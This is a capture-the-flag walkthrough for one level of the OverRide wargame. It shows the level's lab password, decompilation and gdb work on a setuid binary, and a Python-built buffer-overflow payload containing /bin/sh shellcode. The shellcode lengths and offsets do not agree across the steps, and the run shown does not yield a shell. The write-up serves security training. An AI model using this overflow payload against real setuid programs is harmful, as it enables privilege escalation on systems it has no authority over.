# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level01@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).
This ".pass" file is located at the home root of each (level00 exclu) user.

***********************************

## LOGIN
Login: level01
password : uSq2ehEGT6c9S24zbshexZQBXUGrncxn5sD5QfGL

## Check the home directory and permissions
```bash
level01@OverRide:~$ ls -l
total 8
-rwsr-s---+ 1 level02 users 7360 Sep 10  2016 level01
```
We have an executable file level01 with suid bit set.

## Try to run the executable
```bash
level01@OverRide:~$ ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: aaa
verifying username....

nope, incorrect username...
```
The program is asking for a username, we need to find a way to bypass this.

## Check the file type
```bash
level01@OverRide:~$ file level01
level01: setuid setgid ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0x923fd646950abba3d31df70cad30a6a5ab5760e8, not stripped
```
it’s a 32-bit ELF executable

## Decompile the executable with Ghidra software or online Decompiler Explorer (https://dogbolt.org)
- Open the executable in Ghidra, we need to import locally the executable.
The best view here is with angr in dogbolt.org.
```bash
scp -P 42420 level01@127.0.0.1:level01 .
level01 100% 7360     2.4MB/s   00:00
```
See source file for the decompiled code.

## Check the decompiled code
You have to enter a usernam of 7 characters, and the program will check if the username is "dat_wil" or not.
Then you will have to enter a password of 5 characters, and the program will check if the password is "admin" or not.
In all cases you will get the incorrect password due to the condition:
```c
    v1 = verify_user_pass(&v0);
    if (v1 && !v1)
        return 0;
```

``` bash
level01@OverRide:~$ ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password:
admin
nope, incorrect password...
```

## Get the Array address
fgets(&v0,100,stdin); &v0 is at 0x0804856d

``` bash
level01@OverRide:~$ gdb level01
<...>
(gdb) break *0x0804856d
Breakpoint 1 at 0x804856d
(gdb) run
Starting program: /home/users/level01/level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password:

Breakpoint 1, 0x0804856d in main ()
(gdb) info registers esp
esp            0xffffd680	0xffffd680
```
> We have EAX=>local_54,[ESP + 0x1c] then ESP(0xffffd680) + 0x1c = 0xffffd69c

we can inspect the array v0[64] at this address with "x/64xb 0xffffd69c"
Let's try if we write in the correct address, admin in hexa is "0x61 0x64 0x6d 0x69 0x6e" :
```bash
(gdb) s
Single stepping until exit from function main,
which has no line number information.
admin
nope, incorrect password...

0xf7e45513 in __libc_start_main () from /lib32/libc.so.6
(gdb) x/64xb 0xffffd69c
0xffffd69c:	0x61	0x64	0x6d	0x69	0x6e	0x0a	0x00	0x00
0xffffd6a4:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
0xffffd6ac:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
0xffffd6b4:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
0xffffd6bc:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
0xffffd6c4:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
0xffffd6cc:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
0xffffd6d4:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
```
We can see that the password is written in the buffer, but we have a newline character at the end 0x0a.
We can try to write the shellcode at the end of the buffer, and then we will have to overwrite the return address with the address of the buffer.

## Get a shellcode to exploit the program with /bin/sh
level01@OverRide:~$ lsb_release -a
No LSB modules are available.
Distributor ID:	Ubuntu
Description:	Ubuntu 12.04.5 LTS
Release:	12.04
Codename:	precise

level01@OverRide:~$ uname -a
Linux OverRide 3.13.0-95-generic #142~precise1-Ubuntu SMP Fri Aug 12 18:20:15 UTC 2016 x86_64 x86_64 x86_64 GNU/Linux

To exploit this then we have to execute a shellcode with the 'fgets(&v0, 100, stdin)' of 100bytes over the 'char v0[64]'.

* Find a 'execve /bin/sh' shellcode for the architecture on
Shell-Storm: https://shell-storm.org/shellcode/
Exploit-DB: https://www.exploit-db.com/shellcodes
Useful link : https://repository.root-me.org/Exploitation%20-%20Système/Unix/FR%20-%20Stack%20Bug%20-%20Exploitation%20avancee%20de%20stack%20overflow.pdf

* Get a shellcode to execve the /bin/sh on Linux x86 (28 bytes)
Source : https://shell-storm.org/shellcode/files/shellcode-811.html

``` c
char shellcode[] = "\x31\xc0\x50\x68\x2f\x2f\x73"
                   "\x68\x68\x2f\x62\x69\x6e\x89"
                   "\xe3\x89\xc1\x89\xc2\xb0\x0b"
                   "\xcd\x80\x31\xc0\x40\xcd\x80";
```

## Exploit explanation
Shellcode address is after buffer address aligned on 4 bytes, we have to send :
the address of the shellcode + the shellcode + padding to complete + the address of the buffer to overflow the 76 bytes allocated for the v0.

shellcodeAddress = 0xffffd69c + (64 - 28 = 0x24) = 0xffffd6c0

``` python
python -c "
username = b'dat_wil\\n'
shellcode = b'\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f\\x62\\x69\\x6e\\x89\\xe3\\x89\\xc1\\x89\\xc2\\xb0\\x0b\\xcd\\x80'
nop_sled = b'\\x90' * (64 - len(shellcode))
padding = b'A' * 12
ret_addr = b'\\x9c\\xd6\\xff\\xff'
exploit = username + nop_sled + shellcode + padding + ret_addr
with open('/tmp/payload', 'wb') as f:
    f.write(exploit)
"
```

Then have to launch the program with the payload as input:
```bash
(cat /tmp/payload ; cat) | ./level01
```

* Check the file creation
``` bash
level01@OverRide:~$ hexdump -C /tmp/payload
00000000  64 61 74 5f 77 69 6c 0a  90 90 90 90 90 90 90 90  |dat_wil.........|
00000010  90 90 90 90 90 90 90 90  90 90 90 90 90 90 90 90  |................|
*
00000030  90 31 c0 50 68 2f 2f 73  68 68 2f 62 69 6e 89 e3  |.1.Ph//shh/bin..|
00000040  89 c1 89 c2 b0 0b cd 80  41 41 41 41 41 41 41 41  |........AAAAAAAA|
00000050  41 41 41 41 9c d6 ff ff                           |AAAA....|
00000058
level01@OverRide:~$ cat /tmp/payload
dat_wil
�����������������������������������������1�Ph//shh/bin����°
                                                            ̀AAAAAAAAAAAA����level01@OverRide:~$
```


* Execute the exploit
We can run in gdb to check the buffer values and the return address.
```
gdb ./level01
break *0x0804856d
run < /tmp/payload
s
x/64xb 0xffffd69c
x/1wx $ebp+4
```
```bash
level01@OverRide:~$ ./level01 < /tmp/payload
********* ADMIN LOGIN PROMPT *********
Enter Username: verifying username....

Enter Password:
nope, incorrect password...
```
